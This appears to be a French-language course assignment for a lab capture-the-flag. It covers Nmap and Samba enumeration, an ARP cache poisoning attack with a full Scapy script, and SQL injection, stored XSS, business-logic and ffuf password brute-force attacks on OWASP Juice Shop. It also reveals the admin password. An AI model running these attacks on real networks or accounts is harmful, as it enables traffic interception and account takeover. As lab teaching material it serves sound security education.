SUJET

# CTF — Reconnaissance, ARP poisoning et attaques web

## Périmètre

Ce CTF s'exécute uniquement dans la VM Kali et dans les réseaux Docker du laboratoire.

Adresses autorisées :

- `172.23.0.0/24` : DMZ ;
- `172.24.0.0/24` : LAN ;
- `10.99.0.0/24` : réseau ARP ;
- `127.0.0.1:3001` : OWASP Juice Shop.

Ne lance aucune commande contre une adresse publique, le réseau de l'école ou une machine tierce.

## Architecture requise

La configuration de base doit être complétée par `docker-compose.ctf.yml`.

Cette surcharge :

- rend les réseaux `enum21`, `enum22` et `lan` accessibles depuis Kali ;
- ajoute les hôtes factices `.10`, `.11` et `.14` sur la DMZ ;
- construit `host-m` avec Python, Scapy et la capacité `NET_RAW`.

Depuis la racine du dépôt :

```sh
# 1) Vérifie la configuration fusionnée (optionnel mais recommandé)
# 1) Construit et démarre le labo
docker compose \
  -f docker-compose.yml \
  -f docker-compose.ctf.yml \
  up -d --build

# 2) Affiche l'état des conteneurs (optionnel)
docker ps
```

si erreur lors du démarrage du labo :

```sh
cat > .env <<'EOF'
ENUM21_SUBNET=172.23.0.0/24
DMZ_HOST_10_IP=172.23.0.10
DMZ_HOST_11_IP=172.23.0.11
REDIS_IP=172.23.0.13
DMZ_HOST_14_IP=172.23.0.14

ENUM22_SUBNET=172.24.0.0/24
MYSQL_IP=172.24.0.12
SAMBA_IP=172.24.0.13
SNMP_IP=172.24.0.14
APACHE_IP=172.24.0.15

LAN_SUBNET=10.99.0.0/24
LAN_HOST_A_IP=10.99.0.5
LAN_HOST_B_IP=10.99.0.6
LAN_HOST_M_IP=10.99.0.105
EOF
```

---

# PHASE 1 — Reconnaissance et énumération réseau

## Objectif

Construire une carte des hôtes et des services de la DMZ et du LAN, puis récupérer le Flag 1 depuis Samba.

## 1a — Découverte des hôtes

Exécute :

```sh
sudo nmap -sn 172.23.0.0/24
sudo nmap -sn 172.24.0.0/24
```

Résultat attendu :

- la passerelle `.1` de chaque réseau est une interface de Kali ;
- les adresses `.10`, `.11`, `.13` et `.14` répondent sur la DMZ ;
- les adresses `.12`, `.13` et `.14` répondent sur le LAN.

La passerelle `.1` n'est pas un serveur ACME. Docker utilise l'interface de Kali comme passerelle pour le bridge. C'est pourquoi Nmap voit `.1`.

## 1b — Scan des ports et services

```sh
nmap -sV 172.23.0.10,11,13,14
nmap -sV 172.24.0.12,13,14
nmap -sV -p6379 172.23.0.13
sudo nmap -sU -sV -p161 172.24.0.14
```

\> Quels services et quels ports sont exposés ?

## 1c — Énumération Samba

Liste les partages en invité :

```sh
smbclient -L //172.24.0.13 -U '%' -N
```

Accède au partage public :

```sh
smbclient //172.24.0.13/public -U '%' -N -c
```

## Validation du Flag 1

\> Le Flag 1 est caché quelque part dans l'exercice :

---

# PHASE 2 — Task 1 : empoisonnement du cache ARP

## Objectif

Afficher l'adresse Mac de Host M a coté de l'adresse IP de Host A

## 2a — Vérifier les adresses

Entre dans Host M :

```sh
docker exec -ti secu-host-m-1 /bin/sh
```

Dans le shell de Host M, récupère sa MAC :

```sh
cat /sys/class/net/eth0/address
```

Entre ensuite dans Host A depuis un deuxième terminal Kali :

```sh
docker exec -ti secu-host-a-1 /bin/sh
```

Dans le shell de Host A, affiche la table ARP avant l'attaque :

```sh
arp -n
```

## 2b — Lancer la réponse ARP forgée

Retourne dans le shell de Host M.

Lance le script Scapy fourni dans le conteneur :

```sh
python3 /app/arp_poison.py \
  --interface eth0 \
  --target-ip 10.99.0.5 \
  --spoof-ip 10.99.0.6 \
  --count 5
```

Script complet :

```python
#!/usr/bin/env python3

import argparse

from scapy.all import ARP, Ether, get_if_hwaddr, sendp, srp


def discover_mac(interface: str, target_ip: str) -> str:
    answered, _ = srp(
        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=target_ip),
        iface=interface,
        timeout=2,
        verbose=False,
    )

    if not answered:
        raise RuntimeError(f"Impossible de découvrir la MAC de {target_ip}")

    return answered[0][1].hwsrc


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Task 1 SEED : empoisonnement ARP sur Host A"
    )
    parser.add_argument("--interface", default="eth0")
    parser.add_argument("--target-ip", default="10.99.0.5")
    parser.add_argument("--spoof-ip", default="10.99.0.6")
    parser.add_argument("--count", type=int, default=5)
    args = parser.parse_args()

    attacker_mac = get_if_hwaddr(args.interface)
    target_mac = discover_mac(args.interface, args.target_ip)

    packet = (
        Ether(src=attacker_mac, dst=target_mac)
        / ARP(
            op=2,
            hwsrc=attacker_mac,
            psrc=args.spoof_ip,
            hwdst=target_mac,
            pdst=args.target_ip,
        )
    )

    sendp(
        packet,
        iface=args.interface,
        count=args.count,
        inter=0.2,
        verbose=True,
    )

    print(f"MAC Host M ({args.interface}) : {attacker_mac}")
    print(f"MAC Host A ({args.target_ip}) : {target_mac}")
    print(
        f"{args.count} réponses ARP envoyées : "
        f"{args.spoof_ip} -> {attacker_mac} pour {args.target_ip}"
    )


if __name__ == "__main__":
    main()
```

## 2c — Validation

Dans le shell de Host A, affiche à nouveau la table ARP :

```sh
arp -n
```

La ligne attendue est de la forme :

```text
(10.99.0.6) at de:e4:14:e4:48:48 [ether]  on eth0
(10.99.0.105) at de:e4:14:e4:48:48 [ether]  on eth0
```

## Validation du Flag 2

L'exercice est accepté uniquement si :

1. la MAC affichée par Host M est identique à la MAC affichée dans la ligne `10.99.0.6` de Host A ;
2. la ligne correspond à `10.99.0.6` ;
3. l'étudiant fournit les sorties avant/après ;

---

# PHASE 3 — OWASP Juice Shop

## Préparation

Ouvre :

```text
http://127.0.0.1:3001
```

Configure Burp Suite pour intercepter le trafic du navigateur.

Dans toutes les requêtes de cette phase :

- conserve les headers de la requête capturée ;
- remplace uniquement le champ demandé ;
- envoie la requête depuis Burp Repeater.

## 3a — SQL injection : connexion administrateur

Dans la page `http://localhost:3001/#/login` connecte toi en tant qu'administrateur avec l'adresse email `admin@juice-sh.op` grace à la technique d'injection SQL (donc sans utiliser le mot de passe).

## 3b — XSS stockée via création de compte

### Requête à capturer

Crée un compte de test qui servira pour l'injection XSS.

A l'aide de Burp, capture la requête de création de compte et modifie la pour y placer le payload XSS dans le champ `email`

Ensuite :

1. connecte-toi en administrateur avec la requête SQL injection de la phase 3a ;
2. ouvre `http://127.0.0.1:3001/#/administration` ;
3. observe le déclenchement de `alert("xss")`.

## 3c — Logique métier : quantité négative

A l'aide de Burp, intercepte un requête d'ajout au panier et modifie la pour y placer une valeur négative.

Regarde ensuite si ton panier affiche un total négatif.

## 3d — Force brute avec ffuf

Si le fichier `rockyou.txt` n'est pas décompressé :

```sh
sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz
```

Pour evité que ffuf ne prenne pas trop de temps, ecrivez le bon mot de passe vers le debut du fichier.`admin123`

Exécute exactement :

```sh
ffuf -w /usr/share/wordlists/rockyou.txt \
  -X POST \
  -u http://127.0.0.1:3001/rest/user/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@juice-sh.op","password":"FUZZ"}' \
  -mc 200 \
  -fr 'Invalid email or password'
```

---

# Critères de remise

Pour chaque phase, l'étudiant remet :

1. les commandes exécutées ;
2. les sorties utiles ;
3. les requêtes Burp modifiées ;
4. les réponses HTTP ;
5. les flags ;
6. une explication courte de chaque mécanisme.
7. une capture d'écran des résultats obtenus.
